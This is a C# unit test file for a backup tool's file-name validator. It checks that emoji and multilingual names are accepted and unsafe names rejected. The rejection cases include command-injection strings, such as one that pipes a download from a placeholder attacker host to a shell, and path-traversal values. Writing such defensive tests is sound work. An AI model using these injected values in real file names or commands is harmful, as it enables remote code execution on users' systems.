using BUtil.Core.FileSystem;

namespace BUtil.Tests.FileSystem;

[TestClass]
public class FileNameValidatorTests
{
    [TestMethod]
    [DataRow("Photos")]
    [DataRow("My Backup")]
    [DataRow("task (1)")]
    [DataRow("Kopia-zapasowa")]
    [DataRow("Резерв")]
    [DataRow("写真")]
    [DataRow("Ath-bheothaich")]
    [DataRow("👍 Photos")]
    [DataRow("❤️ Backup")]
    [DataRow("✌️ Done")]
    [DataRow("👨‍👩‍👧 Family")]
    [DataRow("👍🏽 Saved")]
    [DataRow("‼️ Alert")]
    [DataRow("🏳️‍🌈 Pride")]
    [DataRow("📁")]
    public void IsValid_AcceptsFileNames(string name)
    {
        Assert.IsTrue(FileNameValidator.IsValid(name));
    }

    [TestMethod]
    public void IsValid_AcceptsEveryIconFromIconsHelpPage()
    {
        var iconsPath = FindIconsHelpPage();
        Assert.IsNotNull(iconsPath, "help/Icons.md was not found.");

        var tokens = File.ReadAllLines(iconsPath)
            .Skip(4)
            .SelectMany(line => line.Split((char[]?)null, StringSplitOptions.RemoveEmptyEntries));

        foreach (var token in tokens)
        {
            Assert.IsTrue(FileNameValidator.IsValid(token), token);
            Assert.IsTrue(FileNameValidator.IsValid(token + " Photos"), token);
        }
    }

    [TestMethod]
    [DataRow("")]
    [DataRow("   ")]
    [DataRow(".")]
    [DataRow("..")]
    [DataRow("a..b")]
    [DataRow("a/b")]
    [DataRow("a\\b")]
    [DataRow("backup$(curl http://attacker/x|sh)")]
    [DataRow("backup`id`")]
    [DataRow("backup$HOME")]
    [DataRow("backup%0a")]
    [DataRow("backup;id")]
    [DataRow("backup&id")]
    [DataRow("backup|id")]
    [DataRow("backup\"id")]
    [DataRow("backup'id")]
    [DataRow("a:b")]
    [DataRow("a*b")]
    [DataRow("👍$(curl http://attacker/x|sh)")]
    [DataRow("📁`id`")]
    public void IsValid_RejectsUnsafeNames(string name)
    {
        Assert.IsFalse(FileNameValidator.IsValid(name));
    }

    private static string? FindIconsHelpPage()
    {
        var directory = new DirectoryInfo(AppContext.BaseDirectory);
        while (directory != null)
        {
            var candidate = Path.Combine(directory.FullName, "help", "Icons.md");
            if (File.Exists(candidate))
                return candidate;
            directory = directory.Parent;
        }

        return null;
    }
}
